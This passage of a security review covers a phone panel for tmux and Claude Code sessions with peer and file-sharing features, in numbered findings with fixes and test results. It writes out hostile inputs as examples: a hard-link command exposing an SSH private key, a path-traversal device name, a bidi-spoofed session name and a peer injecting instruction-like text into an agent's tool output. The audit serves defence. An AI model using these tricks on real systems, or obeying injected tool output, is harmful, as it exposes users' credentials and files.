**Scenario.** A card turns yellow, and the user double-taps it, as people do on phones. The second tap lands on `1` or `⏎` and answers the permission prompt "Yes" before the user has read it, or lands on `Esc` or `^C` and interrupts Claude.
- **Cards:** in portrait the bottom card always covers the quick keys.
- **Layout squares:** in landscape they cover the quick keys whatever the window. In portrait they do when the window is more than about 4.2 times as wide (in columns) as it is tall (in rows): the view then turns the layout 90°, and the squares fill the bottom of the screen.

**Evidence.** T6, and [nav.test.ts:21](../web/test/nav.test.ts#L21) fails at `53f7274` (T8).

**Fix and review.** `openPane` calls `sendGuard.hold(id)` before it changes the hash. For `SETTLE_MS` (450 ms, [guards.ts:8](../web/src/controls/guards.ts#L8)) the opened pane's quick keys, mode control and Send then ignore taps, as after a send (F22). A hold without an ack never shortens a longer hold that's already running ([guards.ts:38](../web/src/controls/guards.ts#L38)). Test: [nav.test.ts:21](../web/test/nav.test.ts#L21): opening `%7` sets the hash to `#/p/%257` and holds `%7`, and only `%7`, until `SETTLE_MS` after the call. sec-server re-checked the change, and the test fails on the pristine code (T8).

**Residuals.**
- A deliberate tap within 450 ms of opening a pane is ignored, with nothing on screen to show it: held keys get `aria-disabled` but aren't dimmed ([controls.css:199](../web/src/controls/controls.css#L199)). F22 makes the same trade-off.
- `switchPane` (tabs, tiles and swipes) doesn't hold: there the second tap lands on the same tab or tile.
- A double tap slower than 450 ms counts as two deliberate taps.

**Status:** Fixed.

### F33 — Text on the screen can show a false alert, keep an old one, or hold back a status change (round 3)

- **Severity:** Info. A false red asks the user to look, not to type, and since F31 an alert never hides that a pane needs input.
- **Where:** the alert patterns and `findAlert` in [server/src/status.ts:92-136](../server/src/status.ts#L92-L136), called at [:213](../server/src/status.ts#L213) and [:221](../server/src/status.ts#L221); `sameStatus` and the confirmation in [server/src/poller.ts:51-53](../server/src/poller.ts#L51-L53) and [:211-253](../server/src/poller.ts#L211-L253).

**Problem.** P9 reads alerts from the screen, and the screen also shows text that tools and the model write.
- **False alerts.** On an idle pane, a line gives an alert if its message starts with one of the alert forms, after an optional marker, and it's among the 8 non-empty lines above the prompt box, below the last echoed user message. A tool's output (`⎿ API Error: 503`, printed by a script Claude ran) qualifies, and so does a reply that starts "Rate limit reached …" or "Interrupted". Without a prompt box, the last 6 non-empty lines are searched. Only panes shown as Claude carry an alert ([poller.ts:439-446](../server/src/poller.ts#L439-L446)).
- **Old alerts.** An alert stays while the pane is idle, until the next turn starts, even after the user has dealt with it (P9's design). Since F30, a turn or a prompt that the hooks report hides it at once.
- **Held status.** `sameStatus` compares the alert's text, and a changed status is adopted only when two captures in a row agree. On an idle pane, a matching line whose text changes on every capture keeps the last confirmed status, and the pane gets a confirm capture at most once per `confirmMs` (100 ms by default). Claude's screen is static while it's idle, so this needs a program that keeps redrawing such a line, and a flapping state or mode could do the same before round 3. Since F30, a permission dialog carries no alert, so this can't hold back a prompt.

**Scenario.** Claude runs a script whose last line of output is `API Error: 503`, then ends its turn normally. The card turns red and reads "API error". The user opens the pane and sees what really happened.

**Minimal fix.** None that keeps P9's design. Telling Claude Code's own messages from the text it displays needs a signal from Claude Code itself, such as a hook event that carries the reason a turn stopped, not the screen. Accepted: the card's preview and the focus view show the screen the alert came from.

**Status:** Open (accepted).

### F34 — The layout view keeps three localStorage keys after sign-out, though the review said there was no web storage (round 3)

- **Severity:** Info. Low-sensitivity metadata, which only the app's own origin can read. But it contradicts the earlier "no web storage", and it isn't cleared on sign-out, which F16's account of sign-out implies.
- **Where:** [web/src/lib/decor.ts:76-170](../web/src/lib/decor.ts#L76-L170), the keys at [:76-77](../web/src/lib/decor.ts#L76-L77), and [web/src/views/dashView.ts:6-27](../web/src/views/dashView.ts#L6-L27). The three earlier statements that the app keeps no web storage (the storage row in §2, W11 and "Storage" in §5) now point here.

**Problem.** Three keys are stored for each origin:

| Key | Value | What it reveals |
|---|---|---|
| `ct.dashView` | `cards` or `layout` | the view picked last |
| `ct.paneDecor` | a JSON map from tmux target (`session:window.pane`) to `{symbol?, border?}` | session names, in the keys, and the user's symbols |
| `ct.layoutWindow` | `session:window` | a session name |

No pane titles, directories, screen text, tokens or cookies are stored. Nothing clears these keys: they survive the explicit Sign out, and being signed out by the server (4401, 401). The data isn't shown while signed out; the layout view then shows only "Signed out" (T7).

Each quick tunnel has a new origin, so the decor is lost every time `npm run tunnel` restarts, and each old origin keeps its own copy until the browser evicts it.

**Reading back is safe.**
- Every read goes through `sanitizeDecorMap` ([decor.ts:58](../web/src/lib/decor.ts#L58)), including reads triggered by another tab's `storage` event: at most 200 entries; keys of at most 64 characters, with `__proto__` skipped ([:64](../web/src/lib/decor.ts#L64)); each symbol trimmed and cut to 3 graphemes and 16 UTF-16 units, with Cc, U+2028 and U+2029 dropped; and the border one of four allowed values.
- JSON errors and storage errors (quota full, storage blocked or missing) are caught, and the view falls back to `cards`.
- The size is bounded, at about 25 kB.
- Hostile values written straight into storage were rendered as text or dropped (T7).

**Minimal fix.** An owner decision (§7.1, item 11): clear `ct.paneDecor` and `ct.layoutWindow` on an explicit sign-out (one call where `signOut()` succeeds), or keep the decor on the Mac, in the config dir, where it would also survive tunnel restarts. Either way, update the three statements above. Nits, if this code is touched:
- At 200 entries, new decor is silently refused, and entries for targets that no longer exist are never pruned.
- A target longer than 64 characters can't be decorated.
- The in-memory cache isn't refreshed while the layout view is unmounted, because the `storage` listener is detached then. A change made meanwhile in another tab can be overwritten by this tab's next edit.
- A hand-edited huge symbol costs one O(n) grapheme segmentation per read.

**Status:** Open (owner decision).

### F35 — Decor is keyed by tmux target, so a symbol can move to another pane (round 3)

- **Severity:** Info. The user's own label can end up on another pane. Nothing is typed because of it, and the focus view shows the real pane.
- **Where:** the choice of key in [web/src/lib/decor.ts:1-2](../web/src/lib/decor.ts#L1-L2), and the lookups `decors[r.pane.target]` at [LayoutView.tsx:159](../web/src/views/LayoutView.tsx#L159) and [:171](../web/src/views/LayoutView.tsx#L171).

**Problem.** Decor is keyed by `session:window.pane`, which can point at a different pane later:
- tmux renumbers pane indices when a pane closes;
- `swap-pane`, `move-pane`, `break-pane` and `join-pane` change them;
- a window index can be reused.

A symbol given to one pane then shows up on another. A renamed session loses its decor. With grouped sessions, a pane's target is that of the session `list-panes -a` lists first (P6 keeps the first record), so creating a grouped session can change every target in the group (T4).

**Scenario.** The user marks their production shell, `0:1.3`, with a symbol, then closes pane 1. The shell becomes `0:1.2`, and whatever becomes `0:1.3`, a Claude pane or a new shell, now carries the symbol. The user taps it and types into the wrong pane. The focus view shows the real title and screen, and doesn't show the decor.

**Minimal fix.** Store the pane id with the target, and show the decor only while both match. Show the symbol in the focus view's header too.

**Status:** Open.

### F36 — In a zoomed tmux window the squares overlap (round 3)

- **Severity:** Info. A tap always opens the pane drawn under the finger.
- **Where:** `windowGeometry` in [web/src/lib/layoutMap.ts:53-79](../web/src/lib/layoutMap.ts#L53-L79), fed by the positions in [server/src/tmux.ts:11-14](../server/src/tmux.ts#L11-L14).

**Problem.** In a zoomed window, the zoomed pane reports the whole window, and the other panes keep their old rectangles, with nothing to say the window is zoomed (T4). All the values are valid, so the view doesn't fall back to its grid. The zoomed pane's square covers another pane's completely, and a third square is drawn over a corner of it. Each square is its own button, labelled by its own pane, and the one on top gets the tap, so a tap never opens a pane other than the one drawn there. The covered pane can still be opened from the cards view or the tabs.

**Minimal fix.** Either the server leaves out `left` and `top` for every pane of a zoomed window (`#{window_zoomed_flag}`), which puts that window on the grid, or it sends a `zoomed` field and the view draws only the zoomed pane. The second is a protocol change, and the strict parser's field count goes from 15 to 16 (§7.1, item 12).

**Status:** Open.

### F37 — Label lookups on plain objects trust the server's enum values (round 3)

- **Severity:** Info. Unreachable: the server sends only its own constants (`ClaudeAlertKind`, [protocol.ts:27](../shared/src/protocol.ts#L27)).
- **Where:** `ALERT_LABELS[alert.kind] ?? 'error'` at [web/src/lib/panes.ts:69](../web/src/lib/panes.ts#L69), and `MODE_LABELS[mode] ?? ''` at [:94](../web/src/lib/panes.ts#L94).

**Problem.** An unknown alert kind shows as a red "error", which is right. But the lookup is on a plain object. A kind of `__proto__` returns `Object.prototype`, an object, as a React child: React throws, and the app goes blank. `constructor` or `toString` returns a function as the label. The mode chip has the same pattern.

**Minimal fix.** `Object.hasOwn(ALERT_LABELS, kind) ? ALERT_LABELS[kind] : 'error'`, or maps with a null prototype.

**Status:** Open.

### F38 — New surfaces for F28's bidi controls (round 3)

- **Severity:** Info, as part of F28.
- **Where:** in [web/src/views/LayoutView.tsx](../web/src/views/LayoutView.tsx): the window pills' text, `g.key` ([:132](../web/src/views/LayoutView.tsx#L132)); the editor's heading, `pane.target` ([:240](../web/src/views/LayoutView.tsx#L240)), and its `aria-label` ([:237](../web/src/views/LayoutView.tsx#L237)); each square's `aria-label`, built from the pane's title ([:204](../web/src/views/LayoutView.tsx#L204), [:212](../web/src/views/LayoutView.tsx#L212)); and the user's symbol ([:217-219](../web/src/views/LayoutView.tsx#L217-L219)). On the server, `alert.text` ([status.ts:116](../server/src/status.ts#L116)).

**Problem.**
- **Session names.** The session name in the pills and in the editor's heading is set by programs: any pane can run `tmux rename-session`. The server replaces only ASCII control characters (F27), so U+202A to U+202E, U+2066 to U+2069, U+200E, U+200F and U+061C reach these surfaces. Described in words: a session named `a`, then U+202E, then `2:dorp`, shows a pill for its window 1 that reads `a1:prod:2`.
- **Square labels.** Each square's `aria-label` carries the pane's title, for screen readers.
- **The user's symbol** keeps format characters, bidi controls included. Only Cc, U+2028 and U+2029 are dropped, so that ZWJ and variation selectors keep working for emoji. Whatever is there, the user typed.
- **`alert.text`** is at most 200 code points, cut with `Array.from`, so it never ends in a lone surrogate, but it can hold bidi controls. It goes out in `hello` and `panes`. The web app never renders it.

**Containment.** Each of these surfaces is its own bidi paragraph, so an override can't reorder anything outside it: the pills are `inline-flex` buttons in a flex row, `.lv-ed-name` is a flex item, and in a square `.lv-sym` is a grid item and `.lv-idx` is absolutely positioned.

**Minimal fix.** F28's: strip or mark these characters in `displayTitle`, the session name and the target, or on the server. Drop them in `sanitizeSymbol` too, keeping ZWJ (U+200D) and variation selectors. A client that renders `alert.text` should do the same.

**Status:** Open, with F28 (§7.1, item 3).

### F39 — Smaller notes (round 3)

- **Severity:** Info.
- `windowActive` is in the protocol, but the web app doesn't use it. With grouped sessions it's the current window of the session listed first (T4).
- The squares show status by colour alone. The accessible name carries it, and squares that need input pulse.
- Sign out isn't in the layout view; it's one tap away, through "Cards".
- Cards and squares have no answer buttons. That keeps F30 to F32 down to a key in the focus view. Good; keep it that way.

**Status:** Open (notes).

### 8.4 Verified OK

**Server and protocol**
- **The new pane-list fields can't be forged.** `pane_left`, `pane_top` and `window_active` ([tmux.ts:11-14](../server/src/tmux.ts#L11-L14)) are fixed fields, covered by all of F27's defences: each record is framed by a per-call nonce ([:67-69](../server/src/tmux.ts#L67-L69), [:126](../server/src/tmux.ts#L126)); a record is dropped unless the numbers match `NUM_RE` and `window_active` and `active` are 0 or 1 ([:84-85](../server/src/tmux.ts#L84-L85)); a record needs at least 15 fields, and its text fields are read only if it has exactly 15 ([:83](../server/src/tmux.ts#L83), [:87](../server/src/tmux.ts#L87)); and the four text fields are still cleaned at the source ([:22-23](../server/src/tmux.ts#L22-L23)). So a pane title, session name or directory name can neither forge nor shift a position. Tests: [tmux.integration.test.ts:95](../server/test/tmux.integration.test.ts#L95) (the positions match `display-message`), [:295](../server/test/tmux.integration.test.ts#L295) and [:320](../server/test/tmux.integration.test.ts#L320) (forging), [:342](../server/test/tmux.integration.test.ts#L342) (grouped sessions), and `parsePaneList` from [:365](../server/test/tmux.integration.test.ts#L365).
- **The alert patterns are linear.** Every other regex on the capture path is anchored at the start or literal, and `findAlert` only ever sees a bounded slice: the 25 lines above a dialog, the 28 above a prompt box, or the last 6 non-empty lines. The crafted inputs of T1 each took at most 0.2 ms after F29. `Array.from` on a matched line ([status.ts:116](../server/src/status.ts#L116)) is linear too.
- **Alert kinds are a closed set.** The server only ever sets one of the three constants of `ClaudeAlertKind` ([protocol.ts:27](../shared/src/protocol.ts#L27)).
- **No new way in.** No new message type, input path or endpoint: the positions and alerts ride on the existing `hello` and `panes` messages, from the same `list-panes` call with three more fields. An alert goes out only for a pane shown as Claude, only while it isn't working, and, since F30, only with the state the screen was read with.

**`web/`**
- **Injection.** Every pane-derived string in the new code is a React text child or a React-escaped attribute: the symbol, title, target, `g.key` and `pane.index`, including the `aria-label`s, the `PaneBadges` `title` and `data-mode` and `data-kind`. `data-tone` takes only fixed values. Every style value is a number: the squares' position and size ([LayoutView.tsx:198-203](../web/src/views/LayoutView.tsx#L198-L203)), `--aspect` ([:154](../web/src/views/LayoutView.tsx#L154)) and the rotation ([:110-112](../web/src/views/LayoutView.tsx#L110-L112)). `data-border` takes only the four allowed values, and the CSS matches only those ([LayoutView.css:153-155](../web/src/views/LayoutView.css#L153-L155)). There's no new `dangerouslySetInnerHTML`, `innerHTML`, `setAttribute` or `url(`: the only HTML sinks are still [TerminalView.tsx:16](../web/src/views/TerminalView.tsx#L16) and [:64](../web/src/views/TerminalView.tsx#L64).
- **Bad or huge geometry.** The server accepts only non-negative integers of up to 10 digits. `hasPos` ([layoutMap.ts:50-51](../web/src/lib/layoutMap.ts#L50-L51)) requires a finite `left` and `top`, and `cols` and `rows` above 0, for every pane, or the whole window uses the grid, so there's no division by zero. `fitStage` checks `aspect > 0` ([:95-101](../web/src/lib/layoutMap.ts#L95-L101)). Huge values make tiny squares without throwing, everything is O(n) in panes, and the window pills scroll, so Edit and Cards stay reachable with hundreds of windows.
- **Stored data** is validated on every read, including reads from other tabs, and quota and blocked storage are handled (F34, T7).
- **Optional P9 fields.** An older server, with no `left` and `top`, gets the grid. No `alert` means no red; an alert while working is ignored; an unknown alert kind shows a red "error", and an unknown state "—". `PaneCard`'s memo comparison includes `alert.kind`, so a card re-renders when its alert changes.
- **The colours agree after F31.** The card and its pill, the header counts (in both views), the layout square, the window pill's dot, the tab's dot, the title, the badge and the buzz agree for every combination of state and alert ([status-tone.test.ts:65](../web/test/status-tone.test.ts#L65), T5).
- **The mock stays dev-only (F14).** [main.tsx:42](../web/src/main.tsx#L42) loads it only under `import.meta.env.DEV` and `?mock=1`, and the production build has one script and no mock code (§8.5).
- **Sign-out** still clears the panes: after Sign out the connection was `unauthorized` with 0 panes (F16). Only the localStorage keys remain (F34).

### 8.5 Commands and results

| Command | Result |
|---|---|
| `npm run typecheck` | exit 0 |
| `npm test` | server: 17 files, **428/428 passed**; `web/`: 11 files, **109/109 passed**. That's the 527 tests at `53f7274`, plus 5 new server tests and 5 new `web/` tests |
| `npm run build` | exit 0: one script, `index-akbvpwwH.js` (296.52 kB), and `index-DfiP8-V7.css` (44.13 kB) |
| `grep -rlE "installMock\|__ctMock\|__ctStore\|signedOut\|limited=\|MockSocket\|ClaudeSim" web/dist` | no match |
| a scan of the 14 docs, source and test files this review changed, for U+202A–U+202E, U+2066–U+2069, U+200E, U+200F and U+061C | none |
| a check of the 177 links on new or edited lines in this document, `SECURITY.md` and `docs/PROTOCOL.md` | every file and heading exists, and every linked line is in the file |
| the new and rewritten tests on a pristine copy of `53f7274` | they fail without the fixes (T8) |

The timing-sensitive test of §7.1, item 9, passed in all 5 of this round's runs of the server suite. What's left is in §7.1, items 10–15.

## 9. Round 4: file sharing and peers (reviewed 2026-12-27)

File sharing (P16, off by default) lets the panel browse each Mac's home folder and copy files between Macs and LocalSend devices. Peers (P15) put several Macs' panes on one page. Neither had been reviewed. This section reviews both, and its findings start at F40. The numbers F48, F49, F59, F71–F79 and F84–F89 aren't used.

**Bottom line.** A stranger on the same network was the one who mattered: with file sharing on, they could write outside the received-files folder after one tap (F50), and stall or stop the server that serves the panel (F51, F67). A faulty or hostile peer could stop it too (F60). Those are fixed. The review found no way past sign-in, and no way for a path, a symlink, letter case or a Unicode form to get a hidden file, `~/Library` or a listed credential name out, short of a race that needs a local process (F42).

### 9.1 Scope and method

**Scope.**
- **What can be read** (R1): `server/src/files/{scope,browse,parse,index}.ts` and their callers.
- **Transfers** (R2): `server/src/files/{service,host,inbox,space}.ts` and `files/localsend/`. The attacker is a stranger on the same network who can reach the LocalSend port and send multicast.
- **Peers and agents** (R3): the files parts of `server/src/{peers,composite,ws,http}.ts`, `hooks/claudetrol-files.mjs` and `scripts/{files,install-files}.ts`.
- **Also:** a tunnel left running after the server stopped (B1), the Files screen in a browser (T1), and a test of transfers between two servers on one Mac (T2).

**Code state.** The reviews read `17d7723`. The fixes are changes on top of it, and the links and line numbers below are for the tree with those changes. The working notes are not in this repository.

**Who checked what.** R1, R2 and R3 reviewed and wrote no code. X1 (transfers), X2 (peers, service and scripts) and X3 (what can be read) wrote the fixes, each with tests.
- R1 re-checked X3's fixes (F40–F46, then F90–F92 and F94), R2 X1's (F50–F58, then F67–F69), and R3 X2's (F60–F66, then F80–F83).
- The re-checks found new problems, two of them introduced by the fixes: **F67**, High, a crash from the F52 fix, and **F91**, a search queue that could stay stuck, from the F41 fix. Both are fixed and re-checked.
- **Not checked by anyone independent:**
  - The Files screen fixes (T1) and the position of pop-up notices over an incoming request: read by the coordinator of the work, and checked in headless Chrome.
  - B1's tunnel fix: R3 ran the shutdown paths against a fake `cloudflared` with it in place, but did not review the change itself.
  - The F70 fix, made after R2's last pass: only its author.
  - The fixes to T2's four bugs: only their authors. R2 stopped the receiver with uploads in flight without reporting whether the partial files were gone.

**Tests.** After all the fixes, `npm test -w server` (26 files, 650 tests) and `npm test -w web` (15 files, 176 tests) pass, run side by side, and `npm run typecheck` is clean.

**Isolation.** Test servers used their own tmux sockets, ports, temporary config folders and stand-in home folders with dummy files. cloudflared was never run; a fake stood in for it. The default tmux server, `~/.claude` and `~/.config/claudetrol` weren't changed.

### 9.2 Summary

| # | Severity | Status | Finding |
|---|---|---|---|
| F40 | Low | Fixed | The credential-name rules missed backup copies and common secret files |
| F41 | Low | Fixed | A broad search stalled the whole server |
| F42 | Low | Fixed, except size and date | Swapping a parent folder for a link between check and open read a hidden file |
| F43 | Info | Fixed | Some error messages held the absolute path |
| F44 | Info | Fixed, except a dangling link | Through a link, "denied" and "not found" told whether an excluded file existed |
| F45 | Info | Fixed | Search timing could reveal a matching file that was refused |
| F46 | Info | Fixed | A link to the home folder got round "not the whole home folder" |
| F47 | Info | Open (by design) | A hard link to a hidden file is served under its new name |
| F50 | **High** | Fixed | The sender's name was used as a folder path, so files could land outside the inbox |
| F51 | Medium | Fixed | One unauthenticated request stalled the server and could take hundreds of MB |
| F52 | Low | Partly fixed | Trickling connections could block all receiving indefinitely |
| F53 | Low | Partly fixed | A stranger could hold the only prompt and raise it again without limit |
| F54 | Low | Fixed for one address | The nearby-device list could be filled with fakes |
| F55 | Info | Fixed | Transfer titles and the other side's error text weren't cleaned |
| F56 | Info | Fixed | A send showed "done" when the receiver took nothing |
| F57 | Info | Fixed | Shortening a long file name was quadratic |
| F58 | Info | Fixed | Discovery connected to whatever source address a UDP packet claimed |
| F60 | Medium | Fixed | A peer could end the hub with one message |
| F61 | Low | Fixed | A peer's error text reached an agent's terminal unfiltered |
| F62 | Info | Fixed | A peer's file list was used unchecked and could inflate the available space |
| F63 | Info | Partly fixed | A shared peer chooses where the hub sends, and nothing recorded it |
| F64 | Info | Fixed | No limit on push jobs or on screens stored for a peer |
| F65 | Info | Fixed | A peer's transfer entries could push the hub's own out of the list |
| F66 | Info | Fixed | `files:install` followed links and overwrote its backup |
| F67 | **High** | Fixed | One request with no certificate ended the server |
| F68 | Low | Fixed | Withdrawing just before the timeout avoided the growing pause |
| F69 | Low | Fixed for trusted devices | Two addresses could keep every large offer out |
| F70 | Low | Fixed (not re-checked) | A `101` answer left a send stuck, and Cancel did nothing |
| F80 | Low | Fixed | A peer's long lists of saved paths could end the hub |
| F81 | Low | Fixed | `claudetrol-files ls` printed a peer's `hidden` field raw |
| F82 | Info | Fixed | The log of a peer's send named only the first address |
| F83 | Info | Fixed | A shared peer could use up every send slot |
| F90 | Low | Fixed | Duplicate and rotated copies of secret files were still served |
| F91 | Low | Fixed | One disk call that never returned stopped all searches until a restart |
| F92 | Info | Fixed | A broad search could miss the exact match |
| F93 | Info | Open | One client can push another's waiting search out of the queue |
| F94 | Info | Fixed for folders | Some ordinary names became hidden |
| F95 | Info | Open | A queued search can outlast the 20 s request timeout |
| F96 | Info | Open (unconfirmed) | Disk calls that were given up on still hold Node's file system threads |
| F97 | Info | Open | Some copy names still get through |

### 9.3 Findings

### F40, F90 — Secret files under other names (round 4)

- **Severity:** Low. **Where:** the name rules in [scope.ts:10-75](../server/src/files/scope.ts#L10-L75).
- **Problem.** `credentials.json.bak`, `server.pem.bak`, `terraform.tfstate`, `recovery-codes.txt` and `passwords.docx` could be listed, searched and fetched, also by a shared peer or an agent. After the first fix, so could `passwords (1).docx`, `wallet copy.dat` and `server.pem.1` (F90).
- **Fix.** Backup, copy and archive endings are ignored when matching, and more names are known.
- **Residuals.** The rules go by name, so no list is complete. A zipped private `.key` passes, because the content check sees a zip file, as for a Keynote deck.
- **Status:** Fixed.

### F41, F91 — Search and the server's one thread (round 4)

- **Severity:** Low. Signed-in clients and peers only. **Where:** [browse.ts:107](../server/src/files/browse.ts#L107), [:139](../server/src/files/browse.ts#L139).
- **Problem.** A one-letter search ranked every Spotlight hit on the main thread: 200,000 stubbed hits stalled the server for 1.2 s, and searches could pile up. The first fix ran one search at a time, so a single folder read that never returned (a dead mount, say) then stopped search for everyone until a restart (F91).
- **Fix.** At most 5,000 hits are ranked and 4 MiB of output read; one search runs at a time and 4 wait; a search stops looking after 11 s (2 s when another waits), gives up its turn even if a disk call hangs, and answers `partial`.
- **Status:** Fixed.

### F42 — A folder swapped for a link (round 4)

- **Severity:** Low. It needs a local process that can rename and link inside the home folder while a request runs.
- **Where:** [scope.ts:99](../server/src/files/scope.ts#L99), [:188](../server/src/files/scope.ts#L188).
- **Problem.** The open refused a link only as the last part of the path. Swapping a parent for a link to `.ssh` read the hidden file in 7 of 365,245 tries.
- **Fix.** macOS `O_NOFOLLOW_ANY`, and folders are listed by inode. The same race read nothing in 222,193 tries.
- **Residuals.** Under the race, a listing can show the hidden file's size and date.
- **Status:** Fixed for content and names.

### F50 — A device name with `/` in it escaped the inbox (round 4)

- **Severity:** High. A stranger on the network, after one tap on Accept; a device trusted with "Always accept" needed no tap.
- **Where:** [inbox.ts:12](../server/src/files/inbox.ts#L12), [:60](../server/src/files/inbox.ts#L60), [protocol.ts:39](../server/src/files/localsend/protocol.ts#L39).
- **Problem.** The inbox folder was named after the sender's chosen name, and `/` wasn't replaced. A device calling itself `x/../../somewhere` wrote outside the inbox and outside the home folder. Existing files were never overwritten and file names couldn't start with a dot, but a new file in a folder that runs what it holds would have been enough (reasoned, not run).
- **Fix.** `/` is replaced, both in the name on arrival and in folder names, and the inbox refuses a folder that isn't directly inside it.
- **Status:** Fixed.

### F51 — Parsing before checking (round 4)

- **Severity:** Medium. **Where:** [receiver.ts:18-20](../server/src/files/localsend/receiver.ts#L18-L20), [:239](../server/src/files/localsend/receiver.ts#L239).
- **Problem.** A 4 MB offer was read and parsed before the sender's certificate was looked at. Four connections repeating one stalled the server by up to 0.6 s at a time and took about 930 MB.
- **Fix.** No certificate, no reading. An offer is at most 2 MiB and 100,000 `{`, `[` or `,`.
- **Status:** Fixed.

### F52, F53, F54, F69 — What a stranger on the network can still hold up (round 4)

- **Severity:** Low. Availability of file sharing only; the panel is unaffected.
- **Where:** [receiver.ts:22-30](../server/src/files/localsend/receiver.ts#L22-L30), [:205](../server/src/files/localsend/receiver.ts#L205), [host.ts:48-61](../server/src/files/host.ts#L48-L61), [discovery.ts:11-12](../server/src/files/localsend/discovery.ts#L11-L12).
- **Problem.** From one address, one could hold all 64 connections (F52), raise the only prompt again and again (F53), or fill the device list so the real phone wasn't shown (F54). Certificates are free.
- **Fix.** 16 connections per address and a deadline on everything but uploads; 3 prompts at once, one per device and address, with a pause that grows after a "no"; 2 list entries per address, the oldest entry giving way, and the address shown when two share a name; large offers from unknown devices are limited per address, and trusted devices and your own Macs skip that limit (F69).
- **Residuals, all needing several addresses.** 4 can fill the connections, about 20 s at a time, repeatably. 3 can hold every prompt, and new ones can keep raising them. 32 can push a real device off the list until it announces again, and names that differ only by a look-alike character aren't marked, so the user could send files to an impostor. 8 can keep an unknown device's offer of more than a few hundred files waiting.
- **Status:** Partly fixed.

### F60 — A peer could end the hub (round 4)

- **Severity:** Medium. It takes a compromised or faulty peer, or someone on the path of a plain-`http` peer. It did not need file sharing.
- **Where:** [peers.ts:129](../server/src/peers.ts#L129), [:341](../server/src/peers.ts#L341).
- **Problem.** A message of `null`, or a field of the wrong type or nested very deep, threw where nothing caught it. The process exited, and the peer could do it again after a restart.
- **Fix.** Everything a peer sends is rebuilt field by field, and a message that throws is logged and ignored. Its answers to file requests are checked too.
- **Status:** Fixed.

### F61, F81 — A peer's text in an agent's terminal (round 4)

- **Severity:** Low. **Where:** [claudetrol-files.mjs:69](../hooks/claudetrol-files.mjs#L69), [:114](../hooks/claudetrol-files.mjs#L114), [:143](../hooks/claudetrol-files.mjs#L143).
- **Problem.** A peer's error message, and then its `hidden` field (F81), reached the terminal with escape sequences and newlines, so a peer could write lines that looked like instructions into an agent's tool output.
- **Fix.** Every value from another Mac is cleaned or type-checked before printing. The installed command is a copy: run `npm run files:install` again.
- **Status:** Fixed.

### F67 — One request ended the server (round 4, from the F52 fix)

- **Severity:** High. Anyone on the network, no certificate needed, with file sharing on.
- **Where:** [receiver.ts:200-205](../server/src/files/localsend/receiver.ts#L200-L205).
- **Problem.** The new deadline destroyed `req.socket`, which is `null` once an oversized request has been half read. The error was thrown from a timer, and the process exited about 15 s after the request.
- **Fix.** The socket is taken before anything is read.
- **Status:** Fixed.

### F68 — Giving up to avoid the pause (round 4)

- **Severity:** Low. **Where:** [host.ts:53-61](../server/src/files/host.ts#L53-L61).
- **Problem.** A prompt the sender abandoned cost a flat 5 s, so giving up at 59 s kept a prompt on screen almost all the time.
- **Fix.** Only the first withdrawal costs 5 s; later ones count as a "no".
- **Status:** Fixed.

### F70 — A send that never ended (round 4)

- **Severity:** Low. A hostile device you send to, or one that answers discovery. **Where:** [sender.ts:104-114](../server/src/files/localsend/sender.ts#L104-L114), [:198](../server/src/files/localsend/sender.ts#L198).
- **Problem.** A receiver answering `101 Switching Protocols` produced neither a response nor an error. The send couldn't be cancelled, and 16 such sends used up every send slot until a restart. The code predates the fixes; the F64 limit made it bite.
- **Fix.** A closed request now counts as a failure, each exchange has an overall deadline, and a cancel no longer waits for the receiver.
- **Status:** Fixed, with tests. Only its author has checked it.

### F80 — Saved paths could grow without limit (round 4)

- **Severity:** Low. A hostile peer and about 33 transfers to it.
- **Where:** [parse.ts:71](../server/src/files/parse.ts#L71).
- **Problem.** Each finished transfer kept up to 16 MB of paths from the other Mac, until encoding the list threw and the process exited.
- **Fix.** A transfer keeps at most 200 paths and 32,000 characters.
- **Status:** Fixed.

### B1 — cloudflared outlived the server (round 4)

Not numbered with the findings: it was seen while working, not found by review. cloudflared takes up to 30 s to leave after SIGTERM, and the server exited after about 50 ms; one that ignored the signal was left for good. A leftover tunnel keeps forwarding its address to the port. The server now sends SIGKILL after 1.5 s ([tunnel.ts:40](../server/src/tunnel.ts#L40)) and waits for it to exit ([index.ts:136](../server/src/index.ts#L136)). A SIGKILL of the server itself still leaves it behind. The real cloudflared wasn't run. Related: with file sharing on, the signal handlers had moved behind the start of file sharing, against F21; they are installed first again ([index.ts:155](../server/src/index.ts#L155)).

### Info findings

- **F43–F46:** errors now carry no path; a link into an excluded place answers "denied" whether or not the target exists (except a link straight to a missing file); the slow search no longer depends on refused hits; a link to the home folder is refused as a choice.
- **F47:** `ln ~/.ssh/id_ed25519 ~/notes.txt` makes `notes.txt` shareable. The rules go by path, and making the link takes access to the file.
- **F55–F58:** titles and the other side's messages are cleaned and cut; a send that nothing was taken from fails, and a partly taken one says how many; long names are cut first; discovery answers only addresses on a local subnet.
- **F62:** another Mac's file list, ticket, status and space figures are checked before use.
- **F63:** each send a shared peer asks for is now logged in the server's terminal. It still isn't in the transfer list, isn't stopped by `share off`, and may go to any address.
- **F64–F66, F82, F83:** at most 16 sends run at once, 8 of them for shared peers; screens are kept only for listed panes; each other Mac gets at most 20 transfers and 4 prompts in the list, and can't push out running ones; the installer replaces files instead of writing through links and keeps the first backup; the log names every address.
- **F92–F94:** up to 200 exact name matches are still found past the 5,000 cap; F93 is left; folders called `credentials` and the like are shown again, while the files of those names, and documents such as `secrets.md`, stay hidden on purpose.
- **F95:** with a disk that hangs and several searches queued, the last can answer after 24 s, and its caller sees "did not answer".
- **F96** (reasoned, not reproduced): giving up on a disk call doesn't stop it, so a folder that truly hangs could tie up Node's four file system threads and stall every file read. The code before the fixes did the same.
- **F97:** `credentials 2`, `wallet 2.dat`, `passwords[1].docx` and `server.pem.swp` are still served. No list of names is complete.

**Also found in testing, and fixed.** A cancel by a nearby sender showed as failed; stopping the receiving server left a partial file until the next start; a lost connection showed as `write EPIPE`; a failed multicast announcement was silent. In the Files screen, among smaller things, an incoming request could move under the finger so that a stray tap accepted it, and it now ignores taps for a moment, as in F32.

### 9.4 What held up

- **Paths:** `..`, absolute paths, NUL bytes, stable links to `.ssh`, `~/Library` or outside home, letter case and Unicode folding, and names with control characters were all refused. `mdfind` gets the query through `execFile`, and its results go through the same checks.
- **Accepting without a tap:** the ticket and trust checks use the fingerprint the sender proved, so a claimed one gets nowhere. A ticket can't be used by another certificate or twice, and an upload or cancel from the wrong certificate is refused.
- **Received files:** `..`, `.ssh`, absolute paths and bidi controls in names come out safe; an existing file or link is never followed or overwritten; wrong sizes are rejected and leave nothing; files are saved without execute permission.
